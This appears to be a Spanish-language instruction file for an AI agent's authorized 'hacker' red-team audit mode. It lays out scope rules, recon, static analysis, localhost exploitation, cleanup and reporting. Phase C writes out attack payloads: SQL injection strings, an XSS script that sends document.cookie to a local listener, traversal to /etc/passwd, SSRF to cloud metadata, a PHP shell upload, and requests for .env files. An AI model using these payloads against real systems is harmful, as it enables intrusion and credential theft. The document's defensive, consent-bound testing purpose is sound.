# Modo `hacker` — Auditoría Ofensiva Controlada

> Modo red team interno. Intenta **realmente explotar** vulnerabilidades en el código/infraestructura del usuario para demostrar el riesgo y proponer fix. Solo opera contra recursos que el usuario declara propios.

## Reglas de engagement (ROE) — OBLIGATORIO antes de empezar

Carga `templates/rules-of-engagement.md` y haz que el usuario confirme:

1. **Scope** — qué dominios/IPs/repos están en alcance. Por defecto: solo `localhost`, `127.0.0.1`, `*.test`, `*.local`, `*.dev`, y rutas dentro del cwd. **Cualquier IP/dominio público requiere declaración explícita del usuario** + "soy el propietario del recurso o tengo autorización por escrito".
2. **No DoS** — sin slow loris, sin fuzzing masivo, sin zip/billion-laughs bombs.
3. **No data exfil real** — si se logra extraer datos sensibles, se documentan los primeros 5 caracteres + cantidad total, no el contenido completo.
4. **Rollback** — cualquier cambio en BD/filesystem se revierte al final o se documenta para limpieza.
5. **Trazabilidad** — toda request enviada se loguea en `audits/<fecha>/hacker-trace.log`.
6. **Ventana temporal** — usuario declara horario de ejecución (para evitar choque con backups, jobs, etc.).

Si el usuario no confirma alguno: **abortar modo hacker** y sugerir modo `audit` defensivo.

---

## Fases del modo hacker

### Fase A — Reconocimiento (passive)
Sin enviar nada a red, solo lectura de filesystem:

1. **Inventario de superficie de ataque**:
   - Rutas públicas detectables (controladores, rutas WP, endpoints API)
   - Archivos sensibles potencialmente accesibles (`.env`, `.git/`, `wp-config.php`, `composer.json`, `backup.sql`, `phpinfo.php`)
   - Subdominios mencionados en código/configs
   - Comentarios de código con TODO/FIXME/HACK/credentials

2. **Git history archeology** (`scripts/offensive/git-history-hunter.ps1`):
   - Buscar secretos en historial git completo
   - Commits con palabras: `password`, `secret`, `api_key`, `token`, `private_key`
   - Archivos `.env*` en historial aunque ya borrados
   - Tags y branches abandonados

3. **Análisis de dependencias** (`scripts/offensive/dep-cve-lookup.ps1`):
   - Lista CVEs activos para cada dep de `composer.lock` / `package-lock.json`
   - Si CVE tiene PoC público, marcar como "explotable"

Output: `audits/<fecha>/hacker-recon.md`

### Fase B — Análisis adversarial estático
Va más allá del scan defensivo. Busca **cadenas de vulnerabilidad** (no individual):

1. **Auth bypass chains** (`scripts/offensive/probe-auth-bypass.ps1`):
   - Endpoints sin `permission_callback` o sin `current_user_can` con datos sensibles
   - Funciones admin accesibles sin verificación de rol
   - JWT con `alg: none` o secretos débiles
   - Cookies sin firma o con `HMAC-MD5`

2. **IDOR mapping** (`scripts/offensive/probe-idor.ps1`):
   - Endpoints con `$_GET['id']` / `$_POST['user_id']` que NO verifican ownership
   - REST routes con `/users/{id}` sin permission_callback que comprueben id == current_user

3. **File upload exploitation paths** (`scripts/offensive/probe-file-upload.ps1`):
   - Uploads que confían en `$_FILES['type']` (cliente-controlado)
   - Uploads que NO validan extensión real
   - Carpeta upload dentro del webroot sin `.htaccess` que bloquee ejecución PHP
   - Combinación: subir `.php.jpg` + path traversal en otro endpoint = RCE

4. **SQLi confirmation candidates** (`scripts/offensive/probe-injection.ps1`):
   - Líneas con concatenación en queries
   - Para WordPress: `$wpdb->query("...$var")` sin `prepare()`
   - Funciones que reciben input y construyen queries dinámicas

5. **SSRF surface** (`scripts/offensive/probe-ssrf.ps1`):
   - `file_get_contents`, `curl_exec`, `fopen`, `fsockopen` con input de usuario
   - Webhooks que aceptan URL arbitraria

6. **Deserialization gadgets** (`scripts/offensive/probe-deserialization.ps1`):
   - `unserialize($_*)`
   - Frameworks con clases gadget conocidas (Symfony, Laravel, Monolog, Guzzle)

Output: `audits/<fecha>/hacker-static.md`

### Fase C — Explotación activa controlada (solo si app local corriendo)

**Precondición**: el usuario debe haber declarado que la app está corriendo en localhost. Si no, saltar esta fase.

1. **Confirmar vulnerabilidades sospechosas con PoC mínimo**:
   - **SQLi**: enviar `' OR 1=1-- ` y `'; SELECT SLEEP(2)-- ` (time-based). Confirmar con diferencia de respuesta.
   - **XSS**: enviar `<script>fetch('http://127.0.0.1:9999/x?c='+document.cookie)</script>` y servir listener temporal en `127.0.0.1:9999` para confirmar exfil.
   - **IDOR**: con dos sesiones (user A y user B), intentar acceder a recursos de A desde sesión de B.
   - **CSRF**: enviar POST desde origen distinto sin token, verificar si se ejecuta.
   - **Auth bypass**: intentar acceder a endpoint admin sin auth o con token manipulado.
   - **File upload**: subir `shell.php.jpg` y intentar ejecutarlo.
   - **Path traversal**: probar `../../../etc/passwd` y `..\..\..\windows\win.ini`.
   - **SSRF**: payload `http://127.0.0.1:22`, `http://169.254.169.254/latest/meta-data/` (AWS metadata), `gopher://`, `file://`.
   - **Deserialization**: si gadget chain conocida, generar payload con `phpggc` mentalmente y enviar.

2. **Brute force light** (solo si hay rate limiting que probar):
   - 10 intentos de login con passwords comunes en /login
   - Si **no hay bloqueo después de 10**, hallazgo crítico
   - **Nunca exceder 20 intentos** (no es un brute force real, es prueba de existencia de control)

3. **Information disclosure**:
   - Solicitar archivos típicos: `/.env`, `/.git/config`, `/.git/HEAD`, `/wp-config.php`, `/composer.json`, `/composer.lock`, `/package.json`, `/backup.sql`, `/db.sql`, `/phpinfo.php`, `/info.php`
   - Provocar errores: payload inválido en endpoints, verificar si stack trace se expone
   - Probar verbose errors: `?debug=1`, `?XDEBUG_SESSION_START=1`

4. **Headers de seguridad reales**:
   - `curl -I https://localhost` y verificar HSTS, CSP, X-Content-Type-Options, X-Frame-Options
   - SSL Labs equivalente local: `testssl.sh` o `nmap --script ssl-enum-ciphers -p 443 localhost`

Cada PoC exitoso se documenta con:
- Endpoint vulnerable
- Payload exacto enviado
- Respuesta del servidor (truncada a 5 chars si contiene datos sensibles)
- Severidad (Crítica/Alta/Media/Baja)
- Fix propuesto con snippet de código
- Control normativo violado

Output: `audits/<fecha>/hacker-exploits.md`

### Fase D — Limpieza
1. Eliminar archivos de test creados (uploads, tablas de prueba)
2. Eliminar listeners temporales
3. Verificar que no quedan procesos
4. Confirmar al usuario que el entorno volvió al estado inicial

### Fase E — Informe ofensivo
Genera `audits/<fecha>/hacker-report.md` con `reports/hacker-mode-report-template.md`:

- Resumen ejecutivo (sin tecnicismos)
- Lista de vulnerabilidades demostradas (CRÍTICAS primero)
- Cada vulnerabilidad: descripción, PoC, impacto real, fix
- Vulnerabilidades sospechadas pero no probadas (con razón)
- Plan de remediación priorizado
- Sección "qué hubiera pasado si esto fuera un ataque real" — daño potencial estimado

---

## Catálogos de payloads disponibles

- `catalogs/payloads-sqli.txt` — SQLi clásico, time-based, UNION-based, blind boolean
- `catalogs/payloads-xss.txt` — reflejado, almacenado, DOM, polyglots
- `catalogs/payloads-ssrf.txt` — IPs internas, metadata services, wrappers
- `catalogs/payloads-traversal.txt` — Linux, Windows, doble-encoded
- `catalogs/payloads-deserialization.txt` — gadget chains comunes

---

## Hardening después del modo hacker

Al terminar, si el usuario quiere, ejecutar **modo `audit`** automáticamente para verificar que los fixes propuestos:
1. No introducen regresiones
2. Pasan los checks defensivos
3. Re-probar las vulnerabilidades confirmadas (deben fallar ahora)

Esto cierra el loop: encontrar → demostrar → arreglar → verificar.

---

## Lo que NO hace el modo hacker (límites duros)

- **NO** ataca dominios fuera del scope declarado
- **NO** ejecuta exploits con riesgo de pérdida de datos sin backup confirmado
- **NO** intenta privilege escalation real en SO del servidor
- **NO** instala backdoors ni cuentas persistentes (ni siquiera para "demostrar")
- **NO** usa herramientas externas (Metasploit, Burp activo) — solo lo que se puede hacer con HTTP requests y reading code
- **NO** hace OSINT sobre personas (employees del cliente)
- **NO** intenta phishing o social engineering
- **NO** ejecuta ataques físicos (USB drops, etc.)

Si el usuario pide algo fuera de estos límites: rechazar, explicar por qué, sugerir pentest profesional externo con autorización formal.
